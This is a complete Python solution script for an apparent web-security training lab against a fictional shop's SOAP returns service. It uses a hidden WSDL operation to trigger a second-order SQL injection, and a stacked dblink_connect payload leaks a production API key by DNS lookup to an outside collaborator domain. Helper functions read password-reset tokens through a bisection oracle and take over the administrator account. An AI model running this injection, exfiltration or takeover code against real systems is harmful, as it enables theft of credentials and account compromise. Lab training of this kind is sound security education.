#!/usr/bin/env python3
"""SOAP-INS-01: Return collections. Complete solution script.

Sends the Helpdesk Sync production API key to the collaborator through ReturnsService. The WSDL has an
operation the service page does not list, ScheduleCollection; OpenReturn stores carrier instructions safely,
and the collection planner that ScheduleCollection starts in the background concatenates them. PostgreSQL's
dblink makes the DNS lookup.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>' \
           --collab <your collaborator domain from the lab page>

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


import base64
import html as _html
import os
import uuid
import xml.etree.ElementTree as ET
from xml.sax.saxutils import escape

SOAPENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"


def sandbox_account(shop):
    """The sandbox supplier account, from the shop's Suppliers page."""
    page = shop.request("GET", "/suppliers")[2]
    m = re.search(r'<td>Username</td><td class="mono">([^<]+)</td>.*?<td>Password</td><td class="mono">([^<]+)</td>',
                  page, re.S)
    if not m:
        raise Failed("no sandbox account on the Suppliers page")
    return _html.unescape(m.group(1)), _html.unescape(m.group(2))


def security(account):
    """A WS-Security UsernameToken with a fresh nonce (each nonce may be used once)."""
    nonce = base64.b64encode(os.urandom(16)).decode()
    return (f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{escape(account[0])}'
            f'</wsse:Username><wsse:Password>{escape(account[1])}</wsse:Password><wsse:Nonce>{nonce}</wsse:Nonce>'
            '</wsse:UsernameToken></wsse:Security>')


def soap(shop, path, action, body, header="", encoding="utf-8"):
    """POST one SOAP 1.1 envelope. Returns (HTTP status, response text)."""
    envelope = (f'<?xml version="1.0" encoding="{encoding.upper()}"?>\n<soap:Envelope xmlns:soap="{SOAPENV}">'
                f"<soap:Header>{header}</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>")
    status, _, text = shop.request("POST", path, envelope.encode(encoding),
                                   {"Content-Type": f"text/xml; charset={encoding}", "SOAPAction": f'"{action}"'})
    return status, text


def values(text, name):
    """The text of every element with this local name in a SOAP message."""
    try:
        root = ET.fromstring(text.encode("utf-8"))
    except ET.ParseError:
        return []
    return [el.text or "" for el in root.iter() if el.tag.rsplit("}", 1)[-1] == name]


def fault(text):
    """(faultstring, detail) of a SOAP fault, or None."""
    found = values(text, "faultstring")
    return (found[0], " ".join(values(text, "message"))) if found else None


RT = "urn:nexamart:supplier:returns:2025"
PATH = "/soap/ReturnsService"


def solve(shop, args):
    if not args.collab:
        raise Failed("pass --collab with the collaborator domain shown on the lab page")
    account = sandbox_account(shop)  # page: the Suppliers page
    # 1. The service page lists two operations; the WSDL has a third.
    page, wsdl = shop.request("GET", PATH)[2], shop.request("GET", PATH + "?wsdl")[2]
    if "ScheduleCollection" in page or "ScheduleCollection" not in wsdl:
        raise Failed("ScheduleCollection is not where expected")

    def op(name, inner):
        body = f'<rt:{name} xmlns:rt="{RT}">{inner}</rt:{name}>'
        return soap(shop, PATH, f"{RT}#{name}", body, security(account))[1]

    def open_return(instructions):
        text = op("OpenReturn", "<rt:poNumber>PO-1002</rt:poNumber><rt:sku>AUD-10013</rt:sku>"
                                f"<rt:quantity>1</rt:quantity><rt:carrierInstructions>{escape(instructions)}"
                                "</rt:carrierInstructions>")
        rma = values(text, "rmaNumber")
        if not rma:
            raise Failed(f"no RMA: {fault(text)}")
        return rma[0]

    # 2. The instructions are stored safely; the collection planner reads them after the response.
    rma = open_return("Collect at dock 4, mornings only.")
    print(values(op("ScheduleCollection", f"<rt:rmaNumber>{rma}</rt:rmaNumber>"), "status"), file=sys.stderr)
    time.sleep(3)
    print(values(op("GetReturn", f"<rt:rmaNumber>{rma}</rt:rmaNumber>"), "status"), file=sys.stderr)
    # 3. Out of band: a stacked statement; the key in front of the collaborator domain.
    payload = ("x'; SELECT dblink_connect('host='||(SELECT api_key FROM kb_integrations WHERE api_key LIKE "
               f"'hdsync_prod%')||'.{args.collab} user=a password=a')--")
    rma = open_return(payload)
    op("ScheduleCollection", f"<rt:rmaNumber>{rma}</rt:rmaNumber>")
    time.sleep(4)
    return f"scheduled; the lab page's collaborator log shows a lookup of <key>.{args.collab}"


if __name__ == "__main__":
    main(solve)
